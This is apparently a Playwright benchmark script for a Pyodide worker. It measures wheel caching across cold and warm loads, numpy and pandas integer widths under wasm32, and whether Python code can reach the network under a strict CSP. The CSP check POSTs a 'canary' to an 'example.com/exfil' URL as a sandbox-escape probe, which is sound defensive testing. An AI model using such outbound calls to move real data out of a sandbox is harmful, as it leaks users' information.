import path from 'node:path';
import { chromium } from 'playwright';
import { startServer, warmBrotli } from './server.mjs';
import { save, ROOT } from './lib.mjs';
warmBrotli();
const out = {};
// (1) HTTP cache with a persistent profile: are big wheels served from cache on the second load?
{
  const ctx = await chromium.launchPersistentContext(path.join(ROOT, '.cache', 'playwright_persistent_profile_' + Date.now()), { channel: 'chrome', headless: true });
  const srv = await startServer({ immutable: true }); const page = await ctx.newPage(); const loads = [];
  for (const label of ['cold', 'warm1', 'warm2']) {
    const mark = srv.log.length; await page.goto(srv.origin + '/index.html'); await page.waitForFunction('window.HREADY === true');
    await page.evaluate(() => window.H.start('/worker.js'));
    const t = await page.evaluate(a => window.H.call('boot', a), { indexURL: srv.origin + '/runtime/', packages: ['numpy', 'pandas', 'pyarrow', 'tzdata'], wheels: [], pyFiles: [] });
    const rq = srv.log.slice(mark).filter(r => r.sent);
    loads.push({ label, totalMs: t.total_ms, requests: rq.length, MB: +(rq.reduce((a, r) => a + r.sent, 0) / 1e6).toFixed(2), refetched: rq.map(r => r.url.split('/').pop()) });
  }
  out.persistentProfileHttpCache = loads; console.log(JSON.stringify(loads)); await ctx.close(); await srv.close();
}
// (2) wasm32 integer width + what Python can reach under strict worker CSP
{
  const BASE = "default-src 'self'; worker-src 'self'; connect-src 'self'; script-src 'self' 'wasm-unsafe-eval'";
  const browser = await chromium.launch({ channel: 'chrome', headless: true }); const srv = await startServer({ immutable: true, csp: BASE, workerCsp: BASE });
  const page = await (await browser.newContext()).newPage();
  await page.goto(srv.origin + '/index.html'); await page.waitForFunction('window.HREADY === true'); await page.evaluate(() => window.H.start('/worker.js'));
  await page.evaluate(a => window.H.call('boot', a), { indexURL: srv.origin + '/runtime/', packages: ['numpy', 'pandas', 'pyarrow', 'tzdata'], wheels: [], pyFiles: [] });
  const code = `
import json, numpy as np, pandas as pd, js
r = {}
r['np.array([1]).dtype'] = str(np.array([1]).dtype); r['np.arange(3).dtype'] = str(np.arange(3).dtype); r['intp_bytes'] = np.dtype(np.intp).itemsize
a = np.array([2147483647]); r['np.array([2**31-1]) dtype'] = str(a.dtype)
try:
    r['2**31-1 + 1 (default dtype)'] = int((a + 1)[0])
except Exception as e: r['2**31-1 + 1 (default dtype)'] = 'EXC ' + str(e)
r['sum of 100000 x 30000 (default int array)'] = int(np.full(100000, 30000).sum())
r['same with int64'] = int(np.full(100000, 30000, dtype=np.int64).sum())
r['pandas Index default dtype'] = str(pd.Series([1,2,3]).dtype)
r['np.arange(2**31+5, 2**31+8).dtype'] = str(np.arange(2**31+5, 2**31+8).dtype)
try:
    import pyodide.http
    await pyodide.http.pyfetch('https://example.com/exfil', method='POST', body='canary')
    r['python pyfetch external'] = 'ALLOWED'
except Exception as e: r['python pyfetch external'] = 'BLOCKED ' + type(e).__name__
try:
    await js.fetch('https://example.com/exfil'); r['python js.fetch external'] = 'ALLOWED'
except Exception as e: r['python js.fetch external'] = 'BLOCKED ' + type(e).__name__
r['python can reach JS globals (js module)'] = bool(js.navigator.storage)
json.dumps(r)`;
  out.wasm32AndCsp = JSON.parse(await page.evaluate(c => window.H.call('py', { code: c }), code)); console.log(JSON.stringify(out.wasm32AndCsp, null, 1));
  await browser.close(); await srv.close();
}
save('s9-misc', out);
